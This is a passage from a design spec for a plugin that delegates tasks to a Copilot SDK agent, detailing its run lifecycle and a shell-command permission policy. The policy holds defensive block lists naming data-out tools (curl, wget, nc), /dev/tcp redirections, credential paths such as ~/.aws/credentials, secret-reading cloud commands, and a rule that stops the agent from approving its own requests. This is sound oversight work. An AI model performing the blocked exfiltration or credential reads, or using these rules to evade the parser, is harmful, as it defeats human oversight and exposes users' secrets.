   7. Run the README Install copy command against the installed plugin, then set the owner's picks. It writes the
      real `~/.config/copilot-delegate/models.md`, which `COPILOT_DELEGATE_CONFIG` does not redirect, so a
      rehearsal uses a scratch `HOME`.

   **Rollback:** disable the plugin, move the backup back, restore the symlink, `settings.json` and the memory
   files, and restore or remove `~/.config/copilot-delegate/models.md`. The old skill ignores new fields; an SDK-engine run without a summary is settled by it as failed.
   After 1.0.0, `--engine cli` is an emergency fallback only and warns.

## 3. Architecture

### Repository layout

```
november-skills/
  .claude-plugin/marketplace.json      # {"name": "copilot", "source": "./plugins/copilot"}; no version here
  LICENSE (AGPL-3.0)  README.md  .github/workflows/{ci,release}.yml
  plugins/copilot/
    .claude-plugin/plugin.json         # name, version, license
    LICENSE  skills/delegate/{SKILL.md,models.example.md}
    hooks/hooks.json                   # from 1.0.0: SessionStart → bin/copilot-delegate-setup
    bin/{copilot-delegate,copilot-delegate-setup,tf-readonly}
    lib/  policies/  tests/  docs/  requirements.lock  CHANGELOG.md
```

### Components

| File | Responsibility |
|---|---|
| `bin/copilot-delegate` | Launcher: Python range check, then `lib/copilot_delegate.py`. |
| `bin/copilot-delegate-setup`, `lib/engine_setup.py` | Idempotent, non-blocking engine install; engine hash; failure record; used by the hook and lazily. |
| `lib/copilot_delegate.py` | CLI and options, run bookkeeping (`start_run`, `prepare_run`, `settle`, `current_state`), snapshots, sessions, resume, gc (incl. engines), watchdog, `finalize`, `format_version`, state guard, user config. Engine dispatch, new commands and options. Stdlib only. |
| `lib/policy.py` | Shell parser, known-read / remote-write tables, and the `Policy` object: `pre_tool_use(input)`, `on_permission(request, invocation)` (the judge assessment is in `invocation`, R2-25), pending approvals, decision log. Stdlib only. |
| `lib/sdk_engine.py` | The only SDK importer: `supervise()`, `session_options(meta)`, start-up gates, hook / permission / user-input adapters, event recorder, usage samples, `list_models()`. |
| `lib/sdk_events.py` | `analyse_sdk`, `decide_state_sdk`, the `tail` digest, `progress.json` writer. Stdlib only. |
| `lib/control.py` | Inbox protocol, both sides. |
| `lib/sandbox_config.py` | Per-platform `read` sandbox builder (darwin only in 1.0), host-support check, `sandbox_read_paths` validation, git grants (UD-6, UD-7, R6-02). Stdlib only. |
| `lib/runtime_shim.py` | `setsid`, pid file, stderr redirect, `execv` the runtime with the forwarded flags. |
| `lib/engine_pin.json`, `requirements.lock` | Pins. |
| `tests/fake_runtime.py`, `tests/live/smoke.py`, `tests/fixtures/state-v1/` | Fake runtime; live smoke; previous-format records. |

### Run lifecycle (SDK engine)

1. `cmd_run` → `resolve_options` → state guard → engine present? (else start setup, exit 1) → `start_run`: run dir,
   lease, session lock, `prepare_run` (`prepare_home`, `build_settings`, `compose_prompt`, at `read` the git grants
   and `sandbox_read_paths`; `run.json` holds `format_version`, `engine`, `engine_dir` and the options, including
   `schema`). The SDK dispatch skips `copilot_version()` (which runs the user's `copilot`) and takes the version
   from `engine.json` (R2-26).
2. `_supervise` (venv Python): record itself, `ready`, pre-run snapshot, early-stop check; it holds the engine's
   `in-use.lock` fd handed over by the launcher. Then the asyncio loop.
3. **Before spawning**, start the monitor task: wall-clock deadline (`time.time()`, so sleep counts),
   `stop-requested` and the process table, every 0.5 s (M9). Every later await is raced against it.
4. Env token assertion; start the client through the shim; record the runtime's pid and start time.
5. Gates, each with a timeout: version and protocol pin → account → model in `list_models()` → for a sandboxed
   run, `client.rpc.sandbox.get_host_support()` (UD-6, R7-11).
6. `create_session(session_id=..., **session_options(meta))` and the mode check, or
   `resume_session(uuid, continue_pending_work=False, **session_options(meta))` (the keyword exists only on resume;
   R2-01, n1) followed by `clear_resume_escalation`, `set_mode` and the mode checks; baseline usage sample.
7. `session.send(prompt, response_schema=schema)`. While running: record events, update `progress.json`, answer
   hooks and permission requests from `Policy` (holding pending approvals), poll `control/`.
8. On `session.idle`: usage sample; next FIFO item, else the follow-up check, else end.
9. End, in `finally`, each stage bounded: last usage sample (10 s), `client.stop()` (which detaches; 10 s, then
   `force_stop()`), `stop_processes` (owned ∪ marked), `finalize_once`, release the session and engine locks,
   compress `events.jsonl`. No separate `session.disconnect()` (its detach has no timeout).

`session_options(meta)` (create and resume): `model`, `working_directory`, `permissions={"on_request": …, "mode":
manual|assisted|manual by level (read|auto|all), passed on create only (on resume `set_mode` with the same mapping
after `clear_resume_escalation`; §1 Migration, R4-03), "sandbox": SandboxConfig… at read or with --sandbox}`,
`hooks={"handlers": {"on_pre_tool_use": …}, "enable_repository_hooks": False, "enable_host_hooks": False}`, `tools`,
`inference={"reasoning_effort", "context_tier": "long_context" only with --long-context (R5-14)}`,
`filesystem={"additional_directories": add_dirs}`, `instructions`, `system_message`, `git={"coauthor_enabled":
False}`, `mcp={"disabled_servers": […]}`, `skills={"enabled": False}`, `extensions={"enabled": False}`,
`enable_config_discovery=False`, `events={"streaming": True}` (the recorder is the raw tap of §1, not `on_event`), `interaction` (only with
`--ask`). The contract test checks these keys against both signatures. `filesystem.trust_working_directory` is never
set. Phase 4b (V14, §5 outcomes): `.github/agents` and skills are not loaded, `AGENTS.md` is applied (it follows
`instructions`); the built-in MCP server is `github-mcp-server`.

### New commands

| Command | Output (one JSON object) | Exit |
|---|---|---|
| `send RUN_ID --prompt-file F [--mode immediate\|enqueue] [--request-id ID]` (default `immediate`) | `{run_id, request_id, accepted, mode, message_id, queued, state}` | 0; 3 if the run is not active or closed, is a CLI-engine run, the prompt is empty, or the request id was used with another payload; 1 if a live supervisor does not reply in 15 s |
| `interrupt RUN_ID [--prompt-file F] [--request-id ID]` | `{run_id, interrupted, continues, state}` | 0; 3 if not active or the request id was used with another payload; 1 on no reply |
| `answer RUN_ID (--text T \| --choice N \| --prompt-file F) [--id QID]` | `{run_id, answered, question_id, state}` | 0; 3 if no question is pending, the id differs, the choice is invalid, or it was already resolved |
| `approve RUN_ID --id AID` | `{run_id, approval_id, verdict: "approve", state}` | 0; 3 if `--id` is missing, unknown, or already resolved |
| `deny RUN_ID [--id AID] [--reason T]` | `{run_id, approval_id, verdict: "deny", state}` | 0; 3 if none pending, several pending without `--id`, unknown id, or already resolved; the reason is the model's feedback |
| `tail RUN_ID [--since N] [--wait S]` | `{run_id, state, next, progress, events: [{n, at, kind, text}]}` | 0; 3 for an unknown or CLI-engine run, or a negative or non-finite `--since` or `--wait` (phase 7); `--wait` ends on a listed event, not on skipped bookkeeping |
| `doctor [--set-account LOGIN [--host H]] [--adopt-state] [--engine cli\|sdk]` | `{ok, python, plugin_version, engine: {dir, hash, complete, setup_failed}, sdk: {pinned, installed}, cli: {pinned, path, installed_cli}, account: {expected, source, login, host}, env: {refused_present}, platform, sandbox: {supported, features, read_paths, git_grants}, problems}` | 0 or 1 |

Exit codes stay `0`, `1`, `2`, `3`, `124`. `waiting_input` and `waiting_approval` are active states (124 from
`wait`, `run --wait`, `result`; `status` exits 0). `doctor` warns when `which copilot-delegate` or `which
tf-readonly` points outside
the plugin (m6).

### New options (flags and policy fields)

| Flag | Policy field | Meaning |
|---|---|---|
| `--tools read\|auto\|all` | `tools` | levels (§1); `edit` → exit 3 |
| `--ask`, `--ask-timeout S` | `ask`, `ask_timeout` | allow ask_user; seconds to wait for `answer` (300) |
| `--approval-timeout S` | `approval_timeout` | seconds to wait for `approve`/`deny` (600) |
| `--schema FILE` | `schema` | JSON Schema for the final answer (M14, below) |
| `--system-file FILE` | `system_file` | appended to the system message (`{"mode": "append", "content": …}`) |
| `--instructions-dir DIR` (repeatable) | `instructions_dirs` | `instructions.directories` |
| `--engine cli\|sdk` | — | temporary, phases 2–13; also on `models` and `doctor` |

`--no-instructions` maps to `instructions.skip_custom_instructions=True`. `resume` accepts `--timeout`, `--wait`,
`--prompt-file`, `--no-followup`, `--engine`, and `--tools` under the §1 rule: never wider than the record (`all` →
`auto`|`read`; `auto` or legacy `edit` → `read`) (R2-07, R3-09, R4-11). `--deny-path` without `--sandbox` is a usage
error only at `auto`/`all`; at `read` it adds to the read sandbox, and `--sandbox` at `read` is a no-op (R2-22).

**Schema (M14):** the input is validated up front against a documented subset (`type`, `properties`, `required`,
`items`, `enum`, `additionalProperties`; anything else → exit 3). It is stored in `run.json` and passed as
`response_schema` on the initial send, every enqueue turn, the interrupt continuation, the follow-up and resumed
turns; never on `immediate` (the SDK forbids it). The final answer (the turn's last answer message; phase 10) is
validated in stdlib; a non-JSON or non-conforming answer ends `failed` / `schema_mismatch` with `answer.md` kept.
`--system-file` text and the `--instructions-dir` realpaths are likewise read once and kept in `run.json`, so a
resume re-applies what the run used.

### New and changed summary fields

- New: `engine`, `sdk_version`, `cli_version`, `account`, `turns`, `control` (`[{request_id, type, mode, at,
  dropped}]`), `questions` (`[{id, text, choices, answer, answered_by: caller|timeout|auto}]`), `auto_decisions`,
  `interrupted`, `structured` (parsed answer or `null`), `structured_file`, `events_file`, at `read`
  `sandbox_read_paths` and `sandbox_git_grants` (UD-7, R6-02). `events_file` is the run's event stream; it is
  compressed right after the summary is written, and once that has happened it is at `events_file` + `.xz` if the
  named file is gone. Summaries read afterwards (`result`) name the `.xz` file; if compression fails the raw file
  stays and is named.
- New `failure_reason` values: `account_mismatch`, `engine_mismatch`, `interrupted`, `schema_mismatch`,
  `sandbox_unsupported` (UD-6).
- Running runs: `state` may be `waiting_input` or `waiting_approval`; `status RUN_ID` adds `progress` (`{phase,
  turn, current_tool: {name, target, since}, tool_calls, text_tail, queued, question, approvals, updated}`,
  rewritten at most once a second).
- Unchanged: every field listed in AC-A4.

## 4. Policy specification

All decisions come from a few named functions in `lib/policy.py`. The hook table and the handler table below only
map their results; neither restates a predicate (R3-03).

The design has two sides (R5-01, R5-02). **Approval** is narrow: a shell segment can be rule-approved only if the
parser fully understands it, that is, every word is *plain* (defined below); anything else is undecidable (caller
at `read`, judge at `auto`). **Denial** is broad: `--deny-shell` and `self_control` always also match the
normalised raw command text, whether or not the parse succeeded. Rounds 2–5 found parser holes because the
earlier specs listed bash features to recognise; this design no longer depends on such a list.

### Shell parser (`parse_shell(command)`)

The sandbox stops local writes at `read`, so the parser's job is to find each command, its arguments and its
redirections, not to prove that nothing writes (B4 re-scoped). The result `p` has `p.segments` and
`p.undecidable` (with a reason). **Anything not explicitly recognised below makes the command undecidable**
(R4-01).

1. **Lexer.** A small quote-aware lexer (stdlib only; not `shlex`, whose comment handling drops text that bash
   keeps). Each token is a sequence of parts, each part unquoted, single-quoted or double-quoted, and records
   whether it is adjacent to the previous token. Unbalanced quotes, an unquoted backslash (including a trailing
   backslash or backslash-newline), or a double-quoted backslash before `$`, backtick, `"`, `\` or newline →
   undecidable. A double-quoted backslash before any other character is kept literally, as bash does (item 5;
   R6-12, R7-05).
2. **Separators** (the only ones): unquoted `;`, `&&`, `||`, `|`, `&` and newline. They split the command into
   segments. A trailing `;`, `&` or newline (and blank lines) create no segment; any other empty segment →
   undecidable (R5-17).
3. **Redirections** (the only ones): `[N]<`, `[N]>`, `[N]>>`, `[N]>|`, `[N]<>`, `[N]>&W`, `[N]<&W`, `&>`, and
   `[N]<<<` (here-string: its word is literal text, not a file; `0<<<word` works). `N` is an entirely unquoted,
   digit-only token adjacent to a `<` or `>` operator (never to `&>`); it belongs to the redirection and is removed
   from argv (`2>/dev/null git push` has argv `git push`; in `echo "2">/dev/null` and `echo 2&>o1` the `2` is an
   argument). `W` is the next token. It is an fd duplication only for `>&`/`<&` with an operand of digits or `-`;
   after any other operator a `-` is a file named `-`. `&>>` (a syntax error in bash 3.2), `>&N-` and `<&N-` (fd
   moves), `[N]<&W` with a non-fd `W`, and `[N]>&W` with `N` other than 1 and a non-fd `W` (both
   "ambiguous redirect" in bash; `1>&W` and `>&W` stay output files) make the command undecidable (R7-20, R8-12). Each
   target is removed from argv and recorded in the segment's `inputs` (`<`, `<>`) or `outputs` (`>`, `>>`, `>|`,
   `<>`, `&>`, and `>&W` when `W` is not an fd). A segment with no words left once its redirections are removed (`>
   out.txt`) is undecidable (R2-03, R3-13, R6-10).
4. **Other operators → undecidable:** any other operator token (`|&`, `;;`, `;&`, `&|`, `>>|`, `(`, `)`, `<<`
   here-documents, `<(`, `>(`); `!` at the start of a segment; shell keywords (`if`, `then`, `for`, `while`,
   `case`, `function`, `{`, `}`, …), `eval`, `source`, `.`.
5. **Plain words (R5-01).** Every word of every segment and every redirection target must be *plain*; one that
   is not makes the command undecidable. A word is plain when it consists only of:
   - unquoted characters from `[A-Za-z0-9_./:=,@%+^-]` (`^` for `HEAD^`; R6-12);
   - single-quoted text, with any content (bash takes it literally, so `rg 'error$'` and `jq '.a'` stay plain);
   - double-quoted text without `$`, backtick or `!`, in which `\` appears only before a character other than `$`,
     backtick, `"`, `\` or newline (bash then keeps the backslash literally: `"foo\("`; R6-12);
   - an unquoted `~` in one of two forms: (a) as the whole word, or as the first character followed by an
     unquoted `/`, which is expanded to `HOME` from `build_env` (`~/".aws/credentials"` is plain and expands to
     `$HOME/.aws/credentials`; `~"/x"` and `~""/x` are not plain, since bash does not expand them; R6-10); (b)
     right after a character from `[A-Za-z0-9]` (`HEAD~1`, `main~2..HEAD`), which bash keeps literally (R6-12). Any
     other `~` (`~user`, `a=~/x`, `a:~/x`, `-~`) is not plain. A quoted `~` (`"~"/x`) is literal text,
     not a tilde (R7-14).

   Non-ASCII bytes are not plain. argv[0] must not contain `=` (this covers `NAME=value` and `NAME+=value`), and
   must not start with `%` (amended in phase 3: bash runs `fg %1` for a command word `%1`; this applies to argv[0]
   only, so `echo %1` is an ordinary argument). A
   redirection target starting with `/dev/tcp/` or `/dev/udp/` is not plain (bash opens a network connection;
   R5-05). These rules make `#`, `$`, backticks, globs (`*`, `?`, `[`; the command `[` and its final `]`
   excepted), braces and unquoted backslashes non-plain without listing them. Plain is necessary, not
   sufficient: plain words still go through `in_roots`, `sensitive`, `remote_write` and the flag allowlists.
6. **argv:** after quote removal and tilde expansion. `name` is the basename of argv[0] (`/usr/bin/git` → `git`);
   `qualified` records whether a path was given.
7. **Multi-word tools** (`git`, `gh`, `aws`, `terraform`, `npm`, `yarn`, `pnpm`, `kubectl`): an option before or
   between the subcommand words is allowed only if it is on that tool's skip list; any other → undecidable
   (R4-01, R5-01). Skip lists: git `-C DIR`/`-CDIR` (the base for the segment's path operands), `--no-pager`,
   `-P`; gh `-R`, `--repo`; aws `--profile`, `--region`, `--output`, `--no-cli-pager`, `--color`, `--query`;
   terraform `-chdir=DIR` (the base for its path operands); npm/yarn/pnpm `--registry`, `--cwd`, `-w`,
   `--workspace`; kubectl `-n`, `--namespace`, `--context`.
8. **Opaque commands:** `sh`, `bash`, `zsh`, `dash`, `env`, `sudo`, `nohup`, `time`, `timeout`, `nice`,
   `command` (except `command -v`), `builtin`, `exec`, `stdbuf`, `caffeinate`, `arch`, `xargs`, and `find` with
   `-exec`, `-execdir`, `-ok` or `-okdir` mark the segment `opaque`. They are not unwrapped: an opaque segment is
   never rule-approved (caller at `read`, judge at `auto`, approved at `all` unless a raw deny hits) (R5-02).
9. **`cd`:** only a leading prefix of bare `cd P &&` segments is understood; it sets the base (`in_roots`). Any
   other `cd`, `pushd` or `popd` anywhere in the command (bare, `-`, qualified, with options, redirections or `..`,
   inside a pipeline, after `;`, `||` or `&`) sends the whole command to the caller at `read` and the judge at
   `auto` (R3-04, R5-17, R7-03, R8-01, R9-01).

### Predicates (one function each)

- **`path_in_roots(path, base)`** (literal core; R4-02, R6-07): the string is taken literally, never as shell text,
  so names such as `app/[id]/page.tsx`, `app/(auth)/x`, `My Plan.md` or non-ASCII names are fine. It takes an
  already-expanded path: tilde expansion happens once, at the boundary (R8-06). The shell lexer expands words (item
  5; a quoted `"~"/x` stays the literal relative path `~/x`); the native-tool adapter expands a leading `~` or `~/`
  in a JSON path to `HOME` from `build_env` and treats `~user` as outside. A relative path is joined to `base`: for
  native tools the session's `working_directory` (never the supervisor's own cwd); for shell words the base that
  `in_roots` chooses. Then `realpath` (the parent's realpath for a path that does not exist) must lie inside a read
  root: the cwd, `add_dirs`, the run's `inputs/` and `tmp/`, `home/session-state/<uuid>/`. The git grants and
  `sandbox_read_paths` are never roots (R6-02, UD-7).
- **`in_roots(word, base)`** (shell wrapper; R5-01): the word is plain (item 5; its tilde already expanded), then
  `path_in_roots`. The shell's cwd (the base) starts as `working_directory`; a command without any `cd` keeps it.
  **Tracked `cd` prefix (R7-03, R8-01):** the command may *start* with one or more segments that are exactly `argv
  == ["cd", P]`: unqualified `cd` (`/usr/bin/cd` runs as a child and changes nothing), no options, no redirections,
  `P` plain with no `..` component, `in_roots(P)` true against the current base, and each such segment followed by
  `&&`. Each step sets the base to `realpath(P)`. Without `..`, bash's logical `cd` and the physical path name the
  same directory, so realpath is exact (0 of 1,318 logged `cd X &&` commands contain `..`). After the prefix, the
  segments joined by `&&` or `|` use the tracked base (`cd P && a | b` runs both in `P`). **Untracked `cd` (R9-01):**
  any `cd`, `pushd` or `popd` that is not part of the tracked prefix (including `a || cd P && x`, which may run `x`
  in the original cwd) makes the whole command go to the caller (`decide_shell_read`; judge at `auto`), so an
  untracked cwd change never precedes an approved segment. **Break:** the first `;`, `||`, `&` or newline after a
  tracked prefix leaves the cwd either `working_directory` or the tracked `P`, both in-root, so operand-less reads
  stay safe; every relative path operand and relative redirection target, input or output, in a later segment
  goes to the caller (R8-01, R9-04). Full `cd` tracking beyond the leading prefix stays out
  of scope (§8). **Bases (R7-10):** input and output redirection targets resolve against the shell's cwd, never
  against `-C` or `-chdir` (bash opens them first); a command's own path operands resolve against its `git -C` /
  `terraform -chdir` directory when given (itself resolved against the shell's cwd), else the shell's cwd. git
  revision operands stay paths (against the base, `HEAD~1` and `main..HEAD` resolve in-root), and `git
  diff --no-index` is not on the allowlist (R7-03).
- **`raw_hit(command, tokens)`** (R5-02, R6-04): delete every backslash-newline pair first, then every `'`, `"` and
  `\`; case-fold (the macOS filesystem is case-insensitive, so `GIT push` runs git); split into words on every
  character outside `[a-z0-9_.-]` (so whitespace, `/`, `=`, `,`, braces, `$` and `;` all separate). The rule's
  tokens are normalised the same way. It hits when the tokens appear in that word sequence in order, not necessarily
  adjacent. It runs on the raw text whether or not the parse succeeded. A second normalisation turns each
  backslash-newline into a word boundary instead of deleting it (a `#` comment ends at the newline: `echo a #
  foo\⏎git push` runs `git push`); a hit in either denies (R8-08).
- **`deny_hit(command)`** (`--deny-shell`): a rule (`git push`, `gh:*`, `rm`) is its tokens without `:*`. It hits
  on a parsed match (a segment's argv, skip-listed options skipped, starts with the tokens) **or** a `raw_hit`
  (R6-04). Over-matching is accepted (`rg "git push"` with `--deny-shell "git push"`); the feedback says "the
  command text matches deny rule <rule>; use the grep or view tools to search text" so the model has a way forward
  (M4, R2-23, R5-02).
- **`self_control(command)`** (R2-14): the same parsed-or-raw match for the heads `copilot-delegate`,
  `copilot_delegate.py` (`python3 <plugin>/lib/copilot_delegate.py approve …`; R6-04) and `copilot_delegate`
  (`python3 -m copilot_delegate approve …`; R7-15), each with
  `approve|deny|answer|send|interrupt|stop` (one rule per verb), same feedback. Used at `read` and `auto` only; not
  at `all` (UD-3, rationale in §1 All level).
- **`remote_write(seg)`** (`read` only; checked only on a decidable parse, R6-18). **Known mutations only**;
  anything not listed and not a known read goes to the caller (R3-05, R4-06). A hit on a segment's argv
  (skip-listed options skipped) denies. There is no raw-text `remote_write` check: an undecidable parse already
  goes to the caller, and a decidable parse is exact (phase 3 differential test), so `aws s3 cp s3://b/k -` and
  `rg "git push"` are reads (R6-08). The list:
  - `git push`;
  - `gh pr create|new|comment|merge|edit|close|reopen|review|ready`, `gh issue
    create|new|comment|edit|close|reopen|delete`, `gh run rerun|cancel|delete`, `gh release
    create|new|delete|edit|upload`, `gh repo create|new|delete|edit|fork|rename|archive`, `gh secret|variable
    set|delete|remove`, `gh workflow run|enable|disable` (aliases included, R7-16);
  - `gh api` (not `graphql`) with an explicit non-GET method, or with a field flag
    (`-f/-F/--field/--raw-field/--input`) and no GET method; `-X M` and `--method M` are the same everywhere
    (R6-09);
  - `aws` operations starting with `create- delete- put- update- modify- terminate- stop- reboot- run- invoke-
    send- publish- attach- detach- associate- disassociate- enable- disable- tag- untag- register- deregister-
    restore- copy- import- set- add- remove- reset- cancel- rotate- revoke- authorize-` (not `start-` or
    `execute-`: `logs start-query` and `dynamodb execute-statement` go to the caller; R5-10); `aws s3 rm|rb|mb`;
    `aws s3 mv` with any `s3://` argument; `aws s3 cp|sync` to an `s3://` destination;
  - `terraform apply|destroy|import|taint|untaint|state rm|state mv|state push|force-unlock`;
  - `npm|yarn|pnpm publish`, `yarn npm publish`;
  - `kubectl apply|create|delete|patch|replace|edit|scale|set|label|annotate|expose|run|exec|cp|drain|cordon|
    uncordon|taint|autoscale|attach|port-forward`, `kubectl rollout restart|undo|pause|resume` (R5-10; these stay
    denied although kubectl has no known reads, UD-5).
- **`sensitive(seg)`** (`read` only; R2-06, R5-07). The operation-name part is best effort over large APIs, not an
  enumeration (§7; R6-05):
  - any `--with-decryption`; any `aws secretsmanager` call; any aws operation whose name contains `secret`,
    `password`, `token`, `credential` or `access-details` (`ecr get-login-password`, `sts get-session-token`, `sso
    get-role-credentials`, `lightsail get-instance-access-details`, …); `terraform output`, `terraform show -json`,
    `terraform state pull`; `kubectl get|describe secret*` (UD-5; amended in phase 3: also `get|describe` with a
    manifest selector `-f`/`-k`/`-R` or their long forms, any kubectl `--raw` (the URI is decoded server-side),
    `--flatten`, `--template`, and an `-o`/`--output` value other than `json`, `yaml`, `wide`, `name` or an
    inline `custom-columns=`, `jsonpath=`, `jsonpath-as-json=`, `go-template=`, `template=`); `gh auth status --show-token` or `-t`;
  - any input redirection target, for every command class including `allow_shell` commands, for which `in_roots`
    is false; checked before any command-specific operand handling (R6-06);
  - any **path** for which `in_roots` is false (`cat ~/.aws/credentials` → caller). Paths are, per command class:
    - base set and git: every operand except the declared text operands (the `grep`/`rg` pattern when there is no
      `-e`/`-f`, the `jq` filter, `echo`, `printf`, `test` and `[` arguments, the `date` format, `tr` sets, `find`
      expression operands other than its start paths); every flag value the allowlist marks file-valued (`grep -f`,
      `diff --to-file`, `git blame --contents`, `jq --rawfile|--slurpfile`, …); any other flag value containing `/`;
      `cd` targets (only prefix `cd`s get this far; R9-01); the `git -C` directory; a `jq` filter containing
      `import` or `include` counts as an outside-root read (it can load modules from any search path), and `jq -L`
      and `jq -f`/`--from-file` (which loads a filter program, possibly with `import`, from a file) are not on the
      allowlist (R7-08, R8-02);
    - gh, aws, kubectl, terraform: only `file://…`, `fileb://…` and `@…` values, declared file-valued flags, the
      `terraform -chdir` directory, and the positional operands of `terraform show` and of `tf-readonly`'s
      forwarded subcommands (`tf-readonly fmt DIR`) (R7-09);
  - The sandbox can read `sandbox_read_paths` (default `~/.config/gh`, `~/.aws`) and the git grants, so this check
    is what keeps their files from being read unasked.
- **`known_read(seg)`** (`read` only): the segment is plain and not `opaque`; `shutil.which(name)` on
  `build_env`'s PATH resolves outside the read roots and the run's tmp (R6-11), and if `qualified`,
  argv[0] is absolute and `realpath(argv[0]) == realpath(shutil.which(name))` (R2-04, R5-17); a relative
  qualified argv[0] (`./x`, `sub/x`) is never a known read (R9-02); every flag is on the
  command's allowlist (matched by unique prefix and inside short-option clusters). Commands:
  - **Base set** (each with a flag allowlist; exec-capable flags are never on one: `sort --compress-program`,
    `rg --pre`, `rg --hostname-bin`, git `--ext-diff`/`--textconv`/`--output`, `git grep -O`/
    `--open-files-in-pager`, pager options; nor are flags that follow symlinks out of the roots: `grep -R` /
    `--dereference-recursive`, `rg -L` / `--follow`, `du -L`, `tree -l`, `ls -L`, `find -L` / `-follow`; and
    `diff` with a directory operand, `-r` included, goes to the caller, since it follows symlinked children;
    R8-03, R9-03): `cd` (only inside the tracked prefix; R9-01), and `pwd ls cat head tail wc nl sort uniq grep rg
    file stat du tree diff jq echo printf true test [ date basename dirname realpath which`, and, per UD-4,
    `cut tr comm column uname`, `command -v`, `type`, `find` (without
    `-exec -execdir -ok -okdir -delete -fprint -fprint0 -fprintf -fls`), and `gh auth status` (without
    `--show-token`/`-t`).
  - **git read subcommands** (R3-21): `show log diff grep blame ls-tree ls-files rev-parse cat-file status shortlog
    describe merge-base show-ref for-each-ref name-rev rev-list`.
  - **`tf-readonly`** and the caller's `allow_shell` (also entries inherited from legacy records). The flag rule is
    stated on the parsed segment (R6-03, R7-04): a segment invoking a command or subcommand that has a built-in
    rule (the base set, git read subcommands, the gh/aws/terraform reads) is governed by that rule's flag
    allowlist, whatever `allow_shell` entry it matches, including head-only entries such as `git`. Legacy
    `allow_shell: ["git grep", …]` with `git grep -Ocat` → caller. Only commands without a built-in rule are
    trusted with any flags (R2-05).
  - **Built-in remote reads:** `gh pr view|list|ls|diff|checks|status`, `gh issue view|list`, `gh run view|list`, `gh
    repo view`; `gh api` (not `graphql`) without a method and without field flags, or with a GET method (`-X GET` or
    `--method GET`) and only `-f/--raw-field` values and `-F/--field` values not starting with `@` (`-F k=@file`,
    `--field k=@file` and `--input` → caller; R5-04, R6-09); `aws <service> describe-*|get-*|list-*`, `aws s3 ls`,
    `aws s3 cp s3://… -`, `aws sts get-caller-identity`, `aws logs filter-log-events|get-log-events`; `terraform
    show|validate|version|state list|state show` (not `show -json`, which is `sensitive`). kubectl has no known
    reads (UD-5).
  - **aws flags (amended in phase 3):** a global-option allowlist (`--profile --region --output --query
    --no-cli-pager --color --no-paginate --page-size --max-items --starting-token --cli-read-timeout
    --cli-connect-timeout --cli-binary-format`); parameters of the `describe-*|get-*|list-*` operations accepted by
    name shape (`--[a-z0-9]+(-[a-z0-9]+)*`), except a name equal to or a prefix of a non-allowlisted global
    (`--endpoint-url --no-verify-ssl --ca-bundle --debug --no-sign-request --cli-auto-prompt --cli-input-json
    --cli-input-yaml --generate-cli-skeleton --version`) or of `--with-decryption`; positive option tables with
    arities for `s3 ls`, `s3 cp`, `sts get-caller-identity` and `logs filter-log-events|get-log-events`, each with
    its operand count (`--` ends options only there). A table per operation is not feasible for operations defined
    by verb pattern. Any argument containing `file://`, `fileb://` or shorthand `@=` makes an aws segment not a known
    read and `sensitive` (aws expands `~` and `$VAR` in parameter files and loads them mid-value), in-root files
    included; `s3api get-object` and `s3api get-object-torrent` (an outfile operand) are not known reads.
- **`allow_hit(seg)`** (`--allow-shell`): the segment is plain and not `opaque`, argv[0] passes the same `qualified`
  check (a relative qualified argv[0] never hits; R9-02), its argv (skip-listed options skipped) starts with an
  `--allow-shell` rule's tokens (R3-02), and, if the segment invokes a command or subcommand with a built-in rule,
  every flag is on that rule's allowlist (the same parsed-segment rule as `known_read`; an off-list flag such as
  `git grep -Ocat` under `--allow-shell git` goes to the judge; R7-04).
- **`plain_outputs(seg)`:** no output redirection other than `/dev/null` or an fd duplication (R2-03).
- **`judge_verdict(invocation)`** (R3-07, R4-04, R5-09): `a = invocation.get("assisted_approval_assessment")` (the
  SDK sets the key only when an assessment exists). It branches on `a.status` first: only for `completed` does it
  read `a.recommendation.value` (an enum) and `a.rationale`; `approve` → approve. Everything else → caller:
  `completed` + `requireApproval` (explanation: `rationale`), `excluded` and `not-run` (`reason`), `failed`
  (`reason`, `message`), `unavailable` and a missing key (no explanation). The explanation goes into the pending
  record.

### Decision functions

Each returns `deny` (with feedback), `approve`, `judge` (then `judge_verdict`) or `caller`. Checks run in the
order written; `text` is the raw command text and `p = parse_shell(text)`.

| Function | Order |
|---|---|
| `decide_shell_read(text)` | shell not offered (no `allow_shell`) → deny (R4-11); `deny_hit` or `self_control` → deny; `p.undecidable` → caller; a `remote_write` hit in any segment → deny; a `cd`/`pushd`/`popd` outside the tracked prefix → caller (R9-01); after a break of the tracked prefix, any relative path operand or relative input or output redirection target in a later segment → caller (R9-04); any segment `opaque` or `sensitive` → caller; every segment `known_read` → approve; else → caller (R3-05, R6-08, R6-18) |
| `decide_shell_auto(text)` | `deny_hit` or `self_control` → deny; a `cd`/`pushd`/`popd` outside the tracked prefix → judge (R9-01); `p` decidable and every segment `allow_hit` and `plain_outputs` → approve; else → judge |
| `decide_shell_all(text)` | `deny_hit` → deny; else → approve (no `self_control`, UD-3) |
| `decide_bash_input(level, text)` (`write_bash`, R5-08) | `read`: `decide_shell_read(text)`; `auto`: `deny_hit` or `self_control` → deny, else → judge; `all`: `deny_hit` → deny, else → approve |
| `decide_path_read(args)` | every path in `path` and `paths` (a string or a list) has `path_in_roots(path, working_directory)` (literal, no plain-word rule, after the adapter's single `~` expansion; R6-07, R6-01, R8-06) → approve; else → caller. Amended in phase 3: a `glob` pattern must fit a grammar, else → caller. Model: the glob engine never yields `.` or `..` from a wildcard or a class (it walks directory entries, or protects a leading dot), so after the first wildcard only an explicit dot can traverse. Grammar: the alphabet is `\w @ + , % = . / * ? [ ] { } -` and space (no `~`, `\`, extglob, negation or POSIX classes); a pattern longer than 4096 characters or with braces nested deeper than 16 levels → caller; braces are expanded first (nested; unbalanced, single-alternative, range (`..`), a 65th alternative or more than 64 expansions → caller); per expansion, the components before the first `*`, `?` or `[` are the static prefix, resolved and checked with `path_in_roots` under every search directory (each `path`/`paths` entry, else the cwd; an absolute prefix as is); every later component is `**` or a sequence of safe literals, `*`, `?`, non-negated classes whose `-` is first, last or between two alphanumerics (so no range reaches `.` or `/`), and `.`, where a leading `.` must be followed by a safe literal (not for `grep`/`rg`, whose pattern is a regex); `view` and a typed `read` without a string `path` → caller |

Unknown commands, data-out tools (`curl`, `wget`, `nc`, `ssh`, `scp`, `rsync`), opaque commands, AWS operations
that are neither known reads nor known mutations (`dynamodb query`, `s3api head-object`, `logs start-query`),
`gh api graphql`, `gh release download`, every kubectl read (UD-5) and every undecidable
command end as `caller` at `read` and `judge` at `auto`.

### Git hardening at `read`

